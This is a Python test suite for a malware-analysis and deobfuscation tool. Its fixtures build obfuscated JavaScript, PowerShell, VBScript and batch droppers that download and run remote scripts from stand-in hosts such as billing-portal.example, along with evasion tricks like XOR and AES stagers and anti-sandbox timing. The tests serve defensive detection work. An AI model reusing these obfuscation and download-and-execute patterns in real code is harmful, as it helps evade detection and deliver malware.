"""Obfuscation techniques: static detectors, sandbox instrumentation and events."""

from __future__ import annotations

import importlib.util
import re
from pathlib import Path

import pytest

from docutracex.parsers import javascript as J
from docutracex.parsers import js_techniques as jt


def _sample() -> str:
    import sys
    sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
    import samplegen  # the generator ships encrypted (scripts/make_samples.zip)
    ms = samplegen.load()
    return ms.obf_techniques_js().decode("utf-8")


def _have_v8() -> bool:
    try:
        import STPyV8  # noqa: F401
        return True
    except Exception:  # noqa: BLE001
        return False


def test_static_techniques_on_sample() -> None:
    code = _sample()
    ids = {t["id"]: t for t in jt.static_techniques(code, J.metrics(code)["obfuscation_score"])}
    assert set(ids) == {"arithmetic_literals", "escape_block", "xor_decryptor", "iife_string",
                        "fromcharcode_arith", "payload_key_decryptor", "fake_header"}
    assert ids["escape_block"]["variable"] == "_0xa"
    assert ids["payload_key_decryptor"]["key"] == "Fact2024" and ids["payload_key_decryptor"]["decryptor"] == "dec"
    assert all(t["phase"] == "static" for t in ids.values())


def test_clean_code_has_no_techniques() -> None:
    code = "/* jQuery v3 */\nfunction add(a, b) { return a + b; }\nvar x = add(1, 2);\n"
    assert jt.static_techniques(code, 0) == []


def test_instrument_wraps_declared_xor_functions() -> None:
    code = "function d(a,k){var o='';for(var i=0;i<a.length;i++){o+=String.fromCharCode(a[i]^k.charCodeAt(i%k.length));}return o;}"
    out = jt.instrument(code)
    assert out.endswith(code) and "_dtx_log('xor','d'" in out


def test_from_sandbox_events() -> None:
    sb = {"log": [
        {"kind": "call", "name": "WScript.Sleep", "args": ["15000"]},
        {"kind": "timing", "name": "Date.getTime", "args": [""]},
        {"kind": "timing", "name": "Date.getTime", "args": [""]},
        {"kind": "fromcharcode", "name": "String.fromCharCode", "args": ["WScript"]},
        {"kind": "xor", "name": "dec", "args": ["powershell -nop -c iwr http://x.example/a"]},
    ]}
    ids = {t["id"]: t for t in jt.from_sandbox(sb)}
    assert {"antisandbox_timing", "fromcharcode_resolved", "xor_resolved", "dropped_payload"} <= set(ids)
    assert "15000" in ids["antisandbox_timing"]["evidence"]
    assert ids["dropped_payload"]["payload"].startswith("powershell")
    assert all(t["phase"] == "sandbox" for t in ids.values())


@pytest.mark.skipif(not _have_v8(), reason="STPyV8 not installed")
def test_sample_end_to_end(tmp_path: Path) -> None:
    f = tmp_path / "s.js"
    f.write_text(_sample(), encoding="utf-8")
    res = J.analyze(f, tmp_path, {})
    sc = res["scripts"][0]
    phases = {t["id"]: t["phase"] for t in sc["techniques"]}
    assert phases["payload_key_decryptor"] == "static" and phases["dropped_payload"] == "sandbox"
    assert "billing-portal.example" in next(t for t in sc["techniques"] if t["id"] == "dropped_payload")["payload"]
    rules = {x["rule"] for x in res["findings"]}
    assert {"js_dropped_payload", "js_antisandbox_timing", "js_payload_key_decryptor"} <= rules


def _ms():
    import sys
    sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
    import samplegen  # the generator ships encrypted (scripts/make_samples.zip)
    ms = samplegen.load()
    return ms


def test_ps_xor_deflate_stager_resolves_to_final_stage() -> None:
    from docutracex.parsers import ps_deobf
    r = ps_deobf.deobfuscate(_ms().xor_stager_ps1().decode())
    assert {"xor-base64", "xor-char-array", "decompress"} <= set(r["methods"])
    assert "DownloadString('http://billing-portal.example/inv/stage4.ps1')" in r["code"]
    assert "'http://billing-portal.example/inv/beacon'" in r["code"]


def test_ps_gzip_inline_and_numeric_key() -> None:
    import base64
    import zlib
    from docutracex.parsers import ps_deobf
    final = "Start-Process calc.exe"
    c = zlib.compressobj(9, zlib.DEFLATED, 31)
    b = base64.b64encode(c.compress(final.encode()) + c.flush()).decode()
    cmd = ("IEX (New-Object IO.StreamReader((New-Object IO.Compression.GZipStream([IO.MemoryStream]"
           f"[Convert]::FromBase64String('{b}'),[IO.Compression.CompressionMode]::Decompress)),"
           "[Text.Encoding]::ASCII)).ReadToEnd()")
    assert ps_deobf.deobfuscate(cmd)["code"].strip() == final
    x = base64.b64encode(bytes(ch ^ 0x41 for ch in final.encode())).decode()
    loop = f"$d = [Convert]::FromBase64String('{x}'); foreach ($i in 0..($d.Length-1)) {{ $d[$i] = $d[$i] -bxor 0x41 }}"
    assert final in ps_deobf.deobfuscate(loop)["code"]


def test_binary_base64_is_not_turned_into_garbage() -> None:
    import base64
    import random
    from docutracex.parsers import ps_deobf
    rnd = random.Random(1234)
    for _ in range(50):
        b = base64.b64encode(bytes(rnd.randrange(256) for _ in range(64))).decode()
        cmd = f"$x = [Convert]::FromBase64String('{b}')"
        assert ps_deobf.deobfuscate(cmd)["code"] == cmd


@pytest.fixture()
def client(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    from fastapi.testclient import TestClient
    from docutracex.app import create_app
    from docutracex.config import settings
    monkeypatch.setattr(settings, "cases_dir", tmp_path / "cases")
    (tmp_path / "cases").mkdir()
    return TestClient(create_app())


def _analyze(client, name: str, data: bytes) -> tuple[str, Path]:
    import time
    from docutracex.config import settings
    r = client.post("/api/cases", files={"file": (name, data)}).json()
    tid = r["task"]["id"]
    for _ in range(1200):
        t = next((x for x in client.get("/api/tasks").json()["tasks"] if x["id"] == tid), {})
        if t.get("state") in ("completed", "failed"):
            break
        time.sleep(0.05)
    return r["analysis_id"], settings.cases_dir / r["analysis_id"] / "results"


def _tree(results: Path) -> list[dict]:
    import json
    return json.loads((results / "nested.json").read_text())["tree"]


@pytest.mark.skipif(not _have_v8(), reason="STPyV8 not installed")
def test_chain_js_vbs_powershell_as_nested(client) -> None:
    import json
    _, res = _analyze(client, "sample_chain_dropper.js", _ms().chain_dropper_js())
    tree = _tree(res)
    vbs = next(n for n in tree if n["filename"].endswith(".vbs"))
    assert vbs["decrypted_from"].startswith("JavaScript") and vbs["kind"] == "script"
    assert {"vbscript", "powershell"} <= set(vbs["code"])           # re-analysed by both
    assert {"vbs_shell", "ps_download"} <= {f["rule"] for f in vbs["findings"]}
    iocs = {i["value"] for i in json.loads((res / "iocs.json").read_text())["iocs"]}
    assert "http://billing-portal.example/inv/stage4.ps1" in iocs  # the final stage


@pytest.mark.skipif(not _have_v8(), reason="STPyV8 not installed")
def test_decrypted_stages_are_followed_recursively(client) -> None:
    def xor_js(payload: str, key: str = "k3y") -> str:
        arr = ",".join(str(ord(c) ^ ord(key[i % len(key)])) for i, c in enumerate(payload))
        return (f'var k = "{key}";\nvar d = [{arr}];\n'
                "function dec(a, key) { var o = ''; for (var i = 0; i < a.length; i++) "
                "{ o += String.fromCharCode(a[i] ^ key.charCodeAt(i % key.length)); } return o; }\n"
                "var fso = new ActiveXObject('Scripting.FileSystemObject');\n"
                "fso.CreateTextFile('s.tmp', true).Write(dec(d, k));\n")
    ps = "IEX (New-Object Net.WebClient).DownloadString('http://billing-portal.example/deep.ps1')"
    stage2 = xor_js(ps, "two")                 # JS that decrypts PowerShell
    stage1 = xor_js(stage2, "one")             # JS that decrypts stage2
    _, res = _analyze(client, "deep.js", stage1.encode())
    js2 = next(n for n in _tree(res) if n["filename"].endswith(".js"))
    assert js2["decrypted_from"]
    ps1 = next(n for n in js2["children"] if n["filename"].endswith(".ps1"))
    assert ps1["decrypted_from"] and "ps_download" in {f["rule"] for f in ps1["findings"]}


def test_decrypted_payloads_and_sniffing(tmp_path: Path) -> None:
    import base64
    from docutracex import decrypted
    assert decrypted.sniff_ext("powershell -nop -enc AAAA") == ".ps1"
    assert decrypted.sniff_ext('Dim a\r\nSet a = CreateObject("WScript.Shell")') == ".vbs"
    assert decrypted.sniff_ext("var a = 1; new ActiveXObject('x');") == ".js"
    assert decrypted.sniff_ext("@echo off\r\nset x=1") == ".bat"
    pe = b"MZ" + b"\x90" * 300 + b"This program cannot be run in DOS mode (inert stub)"
    mods = {
        "javascript": {"scripts": [{"location": "a.js", "sandbox": {"log": [
            {"kind": "xor", "name": "dec", "args": ["powershell -nop -c iwr http://x.example/a"]}]}}]},
        "powershell": {"scripts": [{"location": "b.ps1",
                                    "code": f"$x = '{base64.b64encode(pe).decode()}'"}]},
    }
    got = decrypted.payloads_from(mods)
    assert {p["how"] for p in got} == {"js-xor-dec", "powershell-base64"}
    items = decrypted.write(got, tmp_path / "decrypted")
    names = sorted(i["filename"] for i in items)
    assert names[0].endswith(".ps1") and names[1].endswith(".exe")
    assert (tmp_path / "decrypted" / names[1]).read_bytes() == pe


def test_timeout_factor_and_webcrack_gate() -> None:
    from docutracex import config
    from docutracex.parsers.js_webcrack import needs_webcrack
    assert config.tmo(15) == round(15 * config.TIMEOUT_FACTOR)
    assert needs_webcrack(_ms().obf_obfuscatorio_js().decode("utf-8", "replace"))
    assert not needs_webcrack(_sample()) and not needs_webcrack("var a = 1; WScript.Echo(a);")


def test_js_scripts_report_progress(tmp_path: Path) -> None:
    from docutracex import analyze
    events: list[tuple[str, dict]] = []
    html = "".join(f"<script>var a{i} = {i}; document.write('x{i}');</script>" for i in range(5))
    f = tmp_path / "p.html"
    f.write_text(f"<html><body>{html}</body></html>", encoding="utf-8")
    analyze.set_step_listener(lambda ev, rec: events.append((ev, rec)))
    try:
        analyze._notify_step("start", {"step": "javascript: x"})
        res = J.analyze(f, tmp_path / "none", {})
    finally:
        analyze.set_step_listener(None)
    details = [r["detail"] for e, r in events if e == "progress"]
    n = len(res["scripts"])
    assert n >= 2 and details[0] == f"script 0/{n}" and details[-1] == f"script {n}/{n}"
    assert [s["id"] for s in res["scripts"]] == sorted(s["id"] for s in res["scripts"])   # order kept


def test_escape_block_detector_is_linear_on_cut_strings() -> None:
    """A script cut at a size limit leaves a string literal open: the escape
    block detector must not backtrack exponentially (it hung for 10+ min)."""
    import time
    code = 'var x = 1;\nvar blob = "' + "\\x41\\x42" * 60000          # never closed
    t = time.perf_counter()
    jt.static_techniques(code, 6)
    assert time.perf_counter() - t < 5


@pytest.mark.skipif(not _have_v8(), reason="STPyV8 not installed")
def test_wsh_emulation_self_read_drop_and_virtual_clock() -> None:
    code = ('var t0 = new Date().getTime(); WScript.Sleep(5000);'
            'if (new Date().getTime() - t0 < 4000) { WScript.Quit(); }'
            'var fso = WScript.CreateObject("Scripting.FileSystemObject");'
            'var me = fso.OpenTextFile(WScript.ScriptFullName, 1).ReadAll();'
            'var p = WScript.CreateObject("WScript.Shell").ExpandEnvironmentStrings("%TEMP%") + "\\\\x.ps1";'
            'var f = fso.CreateTextFile(p, true); f.Write(me.substring(me.lastIndexOf("//P:") + 4)); f.Close();'
            '//P:Write-Host invoice')
    sb = J.sandbox(code)
    assert sb["error"] is None, sb["error"]
    drops = [e for e in sb["log"] if e["kind"] == "drop"]
    assert drops and drops[0]["name"].endswith("\\x.ps1") and "Temp" in drops[0]["name"]
    assert drops[0]["args"][0] == "Write-Host invoice"          # read its own source
    assert not any(e["name"] == "WScript.Quit" for e in sb["log"])  # passed the Sleep/clock check


def test_ps_var_xor_hex_helper_and_leading_zeros() -> None:
    from docutracex.parsers import ps_deobf
    t = "IEX 'http://billing-portal.example/a'"
    arr = ",".join(f"{ord(c) ^ 70:03d}" for c in t)
    code = (f"$r1=@({arr})\n$rk1=070\n$rs1=-join($r1|ForEach-Object{{[char]([int]$_-bxor$rk1)}})\n"
            "$h = { param($x) $o=New-Object Text.StringBuilder; $i=0; while($i-lt$x.Length){ "
            "[void]$o.Append([char][Convert]::ToInt32($x.Substring($i,2),16)); $i+=2 } $o.ToString() }\n"
            "$s = & $h '5363686564756C652E53657276696365'")
    r = ps_deobf.deobfuscate(code)
    assert {"xor-var-array", "hex-helper"} <= set(r["methods"])
    assert "http://billing-portal.example/a" in r["code"] and "'Schedule.Service'" in r["code"]


@pytest.mark.skipif(not _have_v8(), reason="STPyV8 not installed")
def test_wsh_selfread_sample_end_to_end(client) -> None:
    import json
    _, res = _analyze(client, "sample_wsh_selfread.js", _ms().wsh_selfread_dropper_js())
    js = json.loads((res / "javascript.json").read_text())
    assert js["scripts"][0]["sandbox"]["error"] is None
    assert {"js_sandbox_command", "js_antisandbox_timing"} <= {f["rule"] for f in js["findings"]}
    ps1 = next(n for n in _tree(res) if n["filename"].endswith(".ps1"))
    assert {"ps_download", "ps_iex"} <= {f["rule"] for f in ps1["findings"]}
    iocs = {i["value"] for i in json.loads((res / "iocs.json").read_text())["iocs"]}
    assert "http://billing-portal.example/inv/stage5.ps1" in iocs
    assert not any("downloads\\invoice.js" in v.lower() for v in iocs)   # emulator artefact


def test_rerun_does_not_reanalyse_own_outputs(client) -> None:
    """extracted/code (dumps) and extracted/stages are the app's own output: a
    re-run must not collect them back as new scripts of the sample."""
    import json
    cid, res = _analyze(client, "sample_obf_techniques.js", _ms().obf_techniques_js())
    first = len(json.loads((res / "javascript.json").read_text())["scripts"])
    tid = client.post(f"/api/cases/{cid}/rerun", json={"module": "full"}).json()["task"]["id"]
    import time
    for _ in range(1200):
        t = next((x for x in client.get("/api/tasks").json()["tasks"] if x["id"] == tid), {})
        if t.get("state") in ("completed", "failed"):
            break
        time.sleep(0.05)
    assert len(json.loads((res / "javascript.json").read_text())["scripts"]) == first == 1


def test_rerun_does_not_duplicate_decrypted_stages(client) -> None:
    import json
    import time
    cid, res = _analyze(client, "sample_chain_dropper.js", _ms().chain_dropper_js())
    before = [n["filename"] for n in _tree(res)]
    tid = client.post(f"/api/cases/{cid}/rerun", json={"module": "full"}).json()["task"]["id"]
    for _ in range(1200):
        t = next((x for x in client.get("/api/tasks").json()["tasks"] if x["id"] == tid), {})
        if t.get("state") in ("completed", "failed"):
            break
        time.sleep(0.05)
    assert [n["filename"] for n in _tree(res)] == before and len(before) == len(set(before))


@pytest.mark.skipif(not _have_v8(), reason="STPyV8 not installed")
def test_nested_scripts_surface_in_code_tabs(client) -> None:
    """The .ps1 a dropper writes is analysed as a nested child AND shown in the
    PowerShell tab with its full analysis (once, also after a re-run)."""
    import json
    import time
    cid, res = _analyze(client, "sample_wsh_selfread.js", _ms().wsh_selfread_dropper_js())
    ps = json.loads((res / "powershell.json").read_text())
    nested_ps = [s for s in ps["scripts"] if s.get("from_nested")]
    assert len(nested_ps) == 1 and nested_ps[0]["origin"].startswith("nested › ")
    assert nested_ps[0]["origin"].endswith("_w20240613.ps1 · file:" + nested_ps[0]["location"].split(":", 1)[1])   # the name the script gave it
    assert {"xor-var-array", "hex-helper"} <= set(nested_ps[0]["deob_methods"])
    assert {"ps_persist", "ps_scriptblock"} <= {h["rule"] for h in nested_ps[0]["hits"]}
    tid = client.post(f"/api/cases/{cid}/rerun", json={"module": "full"}).json()["task"]["id"]
    for _ in range(1200):
        t = next((x for x in client.get("/api/tasks").json()["tasks"] if x["id"] == tid), {})
        if t.get("state") in ("completed", "failed"):
            break
        time.sleep(0.05)
    ps = json.loads((res / "powershell.json").read_text())
    assert len([s for s in ps["scripts"] if s.get("from_nested")]) == 1


def test_ps_rules_reflective_hollowing_task_wmi() -> None:
    from docutracex.parsers import script_rules
    code = "\n".join([
        "$d=[AppDomain]::CurrentDomain; if($m.ReturnType -eq [Reflection.Assembly]){}",
        '$h = "C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\MSBuild.exe"',
        "$s = New-Object -ComObject 'Schedule.Service'; $f.RegisterTask('\\x', $xml, 6)",
        "$rc=[scriptblock]::Create($rs)",
        "Invoke-CimMethod -ClassName Win32_Process -MethodName Create",
    ])
    rules = {h["rule"] for h in script_rules.scan(code, script_rules.PS)}
    assert {"ps_reflection_load", "ps_hollow_host", "ps_persist", "ps_scriptblock", "ps_wmi_exec"} <= rules


def test_nested_child_views(client) -> None:
    """Every nested child with its own analysis gets a view served like a case
    (its modules, findings with a source, IOCs, its own children)."""
    import json
    from pathlib import Path as _P
    eml = _P(__file__).resolve().parents[1] / "samples" / "email/sample.eml"
    if not eml.is_file():
        pytest.skip("samples not unpacked")
    cid, res = _analyze(client, "sample.eml", eml.read_bytes())
    tree = _tree(res)
    rtf = next(n for n in tree if n["kind"] == "rtf")
    assert rtf["view_id"] and "rtf" in rtf["view_modules"]
    v = client.get(f"/api/cases/{cid}/nested/{rtf['view_id']}/components").json()
    assert v["nested_view"] and v["filename"] == rtf["filename"] and "rtf" in v["modules"]
    assert v["findings"] and all(f["source"] for f in v["findings"])
    assert len(v["modules"]["nested"]["tree"]) == len(rtf["children"])        # its own children
    deep = rtf["children"][0]
    assert client.get(f"/api/cases/{cid}/nested/{deep['view_id']}/components").status_code == 200
    office = next((n for n in tree if n["kind"] == "ooxml"), None)
    if office:
        ov = client.get(f"/api/cases/{cid}/nested/{office['view_id']}/components").json()
        assert any(k in ov["modules"] for k in ("word", "excel", "powerpoint"))
    assert client.get(f"/api/cases/{cid}/nested/nope/components").status_code == 400
    assert client.get(f"/api/cases/{cid}/nested/{'0' * 16}-000000/components").status_code == 404
    views = sorted(p.name for p in (res / "nested_views").glob("*.json"))
    assert len(views) == len({n["view_id"] for n in tree if n.get("view_id")}
                             | {c["view_id"] for n in tree for c in n.get("children") or [] if c.get("view_id")})


def test_classify_decoded_bytes() -> None:
    import base64
    import gzip
    from docutracex import decrypted as d
    pe = b"MZ" + b"\x90" * 300
    assert d.classify(pe, "x", "o")["ext"] == ".exe"
    inflated = d.classify(gzip.compress(b"server=http://billing-portal.example/c2 interval=3600"), "x", "o")
    assert inflated["text"].startswith("server=") and inflated["how"].endswith("inflated")
    assert d.classify(gzip.compress(pe), "x", "o")["ext"] == ".exe"           # file inside gzip
    import random
    rnd = random.Random(1)
    blob = bytes(rnd.randrange(256) for _ in range(600))
    assert d.classify(blob, "x", "o")["ext"] == ".bin"
    assert d.classify(blob[:100], "x", "o") is None                           # too small to matter
    assert d.classify(b"hi", "x", "o") is None


def test_resolved_literals_only_count_as_files() -> None:
    """A literal the deobfuscator already resolved (gone from the analysed
    code) only becomes a child when it is a FILE; still-encoded literals always."""
    import base64
    import random
    from docutracex import decrypted as d
    rnd = random.Random(2)
    blob = base64.b64encode(bytes(rnd.randrange(256) for _ in range(600))).decode()
    pe = base64.b64encode(b"MZ" + bytes(range(256)) + b"This program cannot be run in DOS mode.").decode()
    sc = {"code_is_deobfuscated": True, "location": "x.ps1",
          "_full_code": f"$a='{blob}'\n$p='{pe}'\n$c='{blob[::-1]}'",
          "_full_deob": f"$a = <# decrypted #> 'Write-Host hi'\n$p = <# decoded #> 'MZ...'\n$c='{blob[::-1]}'"}
    hows = sorted(p["how"] for p in d.payloads_from({"powershell": {"scripts": [sc]}}))
    assert hows == ["powershell-base64", "powershell-base64-blob"]     # the PE (resolved) + the still-encoded blob


def test_encoded_blobs_sample_end_to_end(client) -> None:
    import json
    _, res = _analyze(client, "sample_encoded_blobs.ps1", _ms().encoded_blobs_ps1())
    kids = {n["filename"].rsplit(".", 1)[-1]: n for n in _tree(res)}
    assert {"ini", "bin", "exe"} <= set(kids)
    assert kids["bin"]["entropy"] > 7 and kids["exe"]["kind"] == "binary"
    iocs = {i["value"] for i in json.loads((res / "iocs.json").read_text())["iocs"]}
    assert "http://billing-portal.example/inv/c2" in iocs


def _aes(key: bytes, iv: bytes, data: bytes, ecb: bool = False) -> bytes:
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    pad = 16 - len(data) % 16
    return Cipher(algorithms.AES(key), modes.ECB() if ecb else modes.CBC(iv)).encryptor().update(data + bytes([pad]) * pad)


_PE = (b"MZ" + b"\x90" * 58 + (0x80).to_bytes(4, "little") + b"\x00" * 64
       + b"This program cannot be run in DOS mode. inert stub " * 8)


def test_key_trials_xor_and_aes() -> None:
    from docutracex import decrypted as d
    key, iv = bytes(range(32)), bytes(range(100, 116))
    keys = d.harvest_keys("[byte[]]$k=@(" + ",".join(map(str, key)) + ")\n$iv=@(" + ",".join(map(str, iv))
                          + ")\n$p='Fact2024'")
    assert d.classify(d._xor(_PE, b"\x5a"), "t", "o", keys={})["recipe"] == ["xor(0x5a)", "exe"]
    assert d.classify(d._xor(_PE, b"Fact2024"), "t", "o", keys=keys)["recipe"][-1] == "exe"
    assert d.classify(_aes(key, iv, _PE), "t", "o", keys=keys)["recipe"][0].startswith("aes-256-cbc")
    assert d.classify(iv + _aes(key, iv, _PE), "t", "o", keys={"arrays": [key], "strings": []})["recipe"][-1] == "exe"
    assert d.classify(_aes(key, iv, _PE, ecb=True), "t", "o", keys=keys)["recipe"][0].startswith("aes-256-ecb")


def test_key_trials_no_false_positives() -> None:
    import random
    from docutracex import decrypted as d
    keys = d.harvest_keys("$k=@(" + ",".join(map(str, range(32))) + ")\n$iv=@(" + ",".join(map(str, range(16))) + ")")
    rnd = random.Random(11)
    for _ in range(150):
        for n in (48, 300, 900):
            r = d.classify(bytes(rnd.randrange(256) for _ in range(n)), "t", "o", keys=keys)
            assert r is None or r["recipe"][-1] == "opaque"


def test_securestring_decrypted_in_place() -> None:
    import base64
    from docutracex.parsers import ps_deobf
    iv = bytes(range(16))
    plain = "IEX (New-Object Net.WebClient).DownloadString('http://billing-portal.example/ss.ps1')"
    inner = f"2|{base64.b64encode(iv).decode()}|{_aes(bytes(range(1, 33)), iv, plain.encode('utf-16-le')).hex()}"
    blob = "76492d1116743f0423413b16050a5345" + base64.b64encode(inner.encode("utf-16-le")).decode()
    for code in (f"$e='{blob}'\n$ss = ConvertTo-SecureString $e -Key (1..32)",
                 f"$k=[byte[]](" + ",".join(map(str, range(1, 33))) + f")\n$ss = '{blob}' | ConvertTo-SecureString -Key $k",
                 f"$ss = ConvertTo-SecureString -String '{blob}' -Key @(" + ",".join(map(str, range(1, 33))) + ")"):
        r = ps_deobf.deobfuscate(code)
        assert "securestring" in r["methods"] and "billing-portal.example/ss.ps1" in r["code"]


def test_crypto_loader_sample_end_to_end(client) -> None:
    import json
    _, res = _analyze(client, "sample_crypto_loader.ps1", _ms().crypto_loader_ps1())
    recipes = {tuple(n.get("recipe") or []) for n in _tree(res)}
    # the evaluator names each step (base64 → xor(0x5a), the AES of Open-Cfg) in the recipe
    assert any("base64" in r and "xor(0x5a)" in r and r[-1] == "exe" for r in recipes)
    assert any(any(x.startswith("aes-256-cbc") for x in r) and r[-2:] == ("gzip", "text") for r in recipes if len(r) >= 3)
    ps = json.loads((res / "powershell.json").read_text())["scripts"][0]
    assert "securestring" in ps["deob_methods"]
    iocs = {i["value"] for i in json.loads((res / "iocs.json").read_text())["iocs"]}
    assert {"http://billing-portal.example/inv/aes-c2", "http://billing-portal.example/inv/ss-stage.ps1"} <= iocs


@pytest.mark.skipif(not _have_v8(), reason="STPyV8 not installed")
def test_msxml_binary_drop(client) -> None:
    import base64
    import json
    js = _ms().msxml_dropper_js()
    _, res = _analyze(client, "sample_msxml_dropper.js", js)
    jsr = json.loads((res / "javascript.json").read_text())
    assert {"js_sandbox_drop", "js_sandbox_b64_decode", "js_sandbox_command"} <= {f["rule"] for f in jsr["findings"]}
    exe = next(n for n in _tree(res) if n["filename"].endswith(".exe"))
    assert exe["kind"] == "binary" and exe["recipe"][-1] == "exe"
    b64 = "".join(re.findall(r'"([A-Za-z0-9+/=]+)"', js.decode().split("var xml")[0]))
    assert (res.parent / exe["stored_path"]).read_bytes() == base64.b64decode(b64)   # byte-identical


@pytest.mark.parametrize("src", [
    "&($env:ComSpec[4,15,25]-join'') ('Write-Host hi')",
    ".( $PSHome[4]+$PSHome[30]+'x') ( -join ('ih tsoH-etirW'[-1..-13]) )",
    "& (gcm *ke-e*) ( ('Write-Host XzYhiXzY' -replace 'XzY','') )",
    "iex ( ('127~162~151~164~145~55~110~157~163~164~40~150~151'.Split('~') | ForEach-Object "
    "{ [char]([convert]::ToInt16($_,8)) }) -join '' )",
    "Set-Alias q9 Invoke-Expression; q9 (-join [regex]::Matches('ih tsoH-etirW','.','RightToLeft'))",
    "( 'Write-Host '+'abc').Replace('abc','hi') | .( $ShellId[1]+$ShellId[13]+'x')",
    "[ScriptBlock]::Create(-join [char[]](87,114,105,116,101,45,72,111,115,116,32,104,105)).Invoke()",
    "${env:ComSpec}[4,24,25]-join'' | Out-Null; .($ExecutionContext.InvokeCommand.GetCmdlet('Invoke-Expression')) 'Write-Host hi'",
])
def test_invoke_obfuscation_tricks(src: str) -> None:
    from docutracex.parsers.ps_deobf import deobfuscate
    assert "Write-Host hi" in deobfuscate(src)["code"]


def test_invoke_obfuscation_leaves_quoted_layers_and_plain_code_alone() -> None:
    from docutracex.parsers.ps_deobf import deobfuscate
    # Text inside a still-quoted layer is data: no slicing inside it.
    r = deobfuscate("$s = 'see $PSHome[4] and (gcm *ke-e*)'")
    assert "$PSHome[4]" in r["code"] and "gcm" in r["code"]
    assert deobfuscate("if ($a) { Get-ChildItem C:\\ }")["changed"] is False


def test_invoke_obfuscation_sample_end_to_end(client) -> None:
    import json
    _, res = _analyze(client, "sample_invoke_obfuscation.ps1", _ms().invoke_obfuscation_ps1())
    ps = json.loads((res / "powershell.json").read_text())
    assert "ps_invoke_obfuscation" in {f["rule"] for f in ps["findings"]}
    assert "New-Object Net.WebClient" in ps["scripts"][0]["code"]
    iocs = {i["value"] for i in json.loads((res / "iocs.json").read_text())["iocs"]}
    assert {"http://billing.invoice-portal.example/Factura_2024-0613.pdf.ps1",
            "http://203.0.113.17/inv.ps1"} <= iocs


def _vb_xor(s: str, k: int) -> str:
    return "".join(chr(ord(c) ^ k) for c in s)


_VB_PAY = 'CreateObject("WScript.Shell").Run "calc", 0'


@pytest.mark.parametrize("src", [
    'enc = "' + _vb_xor(_VB_PAY, 23).replace('"', '""') + '"\nFor i = 1 To Len(enc)\n'
    '  dec = dec & Chr(Asc(Mid(enc, i, 1)) Xor 23)\nNext\nExecute dec',
    'h = "' + "".join(f"{ord(c) ^ 0x41:02X}" for c in _VB_PAY) + '"\nk = &H41\nFor i = 1 To Len(h) Step 2\n'
    ' s = s & Chr(CLng("&H" & Mid(h, i, 2)) Xor k)\nNext\nExecuteGlobal s',
    "a = Array(" + ",".join(str(ord(c) ^ 7) for c in _VB_PAY) + ")\r\nFor Each b In a\r\n  r = r & Chr(b Xor 7)\r\nNext\r\nExecute(r)",
    'k = "inv0613"\ne = "' + "".join(f"{ord(c) ^ ord('inv0613'[i % 7]):02x}" for i, c in enumerate(_VB_PAY))
    + '"\nFor i = 1 To Len(e) Step 2\n  o = o & Chr(CLng("&H" & Mid(e, i, 2)) Xor Asc(Mid(k, ((i \\ 2) Mod Len(k)) + 1, 1)))\nNext\nExecute o',
    'Execute Replace("CreaXXteObject(""WScript.Shell"").Run ""calc"", 0", "XX", "")',
    's = "CreateObject(""WScript."\ns = s & "Shell"").Run ""calc"", 0"\nExecute s',
])
def test_vbscript_xor_loops_and_execute(src: str) -> None:
    from docutracex.parsers.vbscript import deobfuscate
    assert _VB_PAY in deobfuscate(src)["code"]


def test_vbscript_chr_arith_and_quoted_layers() -> None:
    from docutracex.parsers.vbscript import deobfuscate, vb_eval
    assert vb_eval("77 Xor 5") == 72 and vb_eval("&H50 - 8") == 72 and vb_eval("__import__") is None
    code = deobfuscate('x = Chr(77 Xor 5) & Mid("zzi!", 3, 2)')["code"]
    assert 'x = "Hi!"' in code
    # A layer still inside quotes is left alone until it is executed.
    assert 'Chr(83)' in deobfuscate('t = "a"" & Chr(83) & ""b"\nMsgBox t')["code"]


def test_vbscript_emulated_with_vipermonkey_when_provisioned(tmp_path: Path, monkeypatch) -> None:
    from docutracex.config import settings
    from docutracex.parsers import vbscript, vipermonkey
    seen = []

    def fake(path, extracted_dir):
        seen.append(path.read_text())
        return {"available": True, "status": "ok_with_findings", "actions": [{"action": "Run", "parameters": "calc"}],
                "artifacts": [], "potential_iocs": [],
                "findings": [{"tool": "vipermonkey", "rule": "vm_execute", "severity": "high",
                              "detail": "Emulated macro would execute a command: Run — calc", "location": "vba-emulation"}]}
    monkeypatch.setattr(type(settings), "pypy_python", lambda self: Path("/fake/pypy"))
    monkeypatch.setattr(vipermonkey, "analyze", fake)
    f = tmp_path / "a.vbs"
    f.write_text('CreateObject("WScript.Shell").Run "calc"')
    res = vbscript.analyze(f, tmp_path / "extracted", {})
    assert seen and "WScript.Shell" in seen[0]
    vm = [x for x in res["findings"] if x["rule"] == "vm_execute"]
    assert vm and "VBScript" in vm[0]["detail"] and vm[0]["location"] == res["scripts"][0]["location"]
    assert res["emulation"][0]["actions"]


def test_vbs_xor_loader_sample_end_to_end(client) -> None:
    import json
    _, res = _analyze(client, "sample_xor_loader.vbs", _ms().xor_loader_vbs())
    vb = json.loads((res / "vbscript.json").read_text())
    sc = vb["scripts"][0]
    assert {"xor-loop", "execute-variable"} <= set(sc["deob_methods"])
    assert 'CreateObject("MSXML2.XMLHTTP")' in sc["code"]
    iocs = {i["value"] for i in json.loads((res / "iocs.json").read_text())["iocs"]}
    assert "http://invoice-cdn.example/Factura_2024-0613.pdf" in iocs
    assert any("198.51.100.23" in v for v in iocs)


_COMSPEC = "C:\\WINDOWS\\system32\\cmd.exe"


@pytest.mark.parametrize("src,want", [
    ("".join(f"%COMSPEC:~{_COMSPEC.rindex(c) - len(_COMSPEC)},1%" for c in "cmd") + " /c echo hi", "cmd /c echo hi"),
    ('cmd /V:ON /C "set a=pXwershell&&call %a:X=o% -c hi"', "call powershell -c hi"),
    ('setlocal EnableDelayedExpansion\nset s=llehsrewop\nfor /L %%i in (9,-1,0) do set "r=!r!!s:~%%i,1!"\n!r! -c hi',
     "\npowershell -c hi"),
    ('setlocal EnableDelayedExpansion\nset c=lrhweops\nfor %%i in (6,5,3,4,1,7,2,4,0,0) do set r=!r!!c:~%%i,1!\n!r! -c hi',
     "\npowershell -c hi"),
    ("set x=abcpowershell\ncall set y=%%x:~3,10%%\n%y% -c hi", "\npowershell -c hi"),
    ('p""ower""shell -c hi', "powershell -c hi"),
    ("set v=xyzpowershell\n%v:*z=% -c hi", "\npowershell -c hi"),
])
def test_batch_dosfuscation(src: str, want: str) -> None:
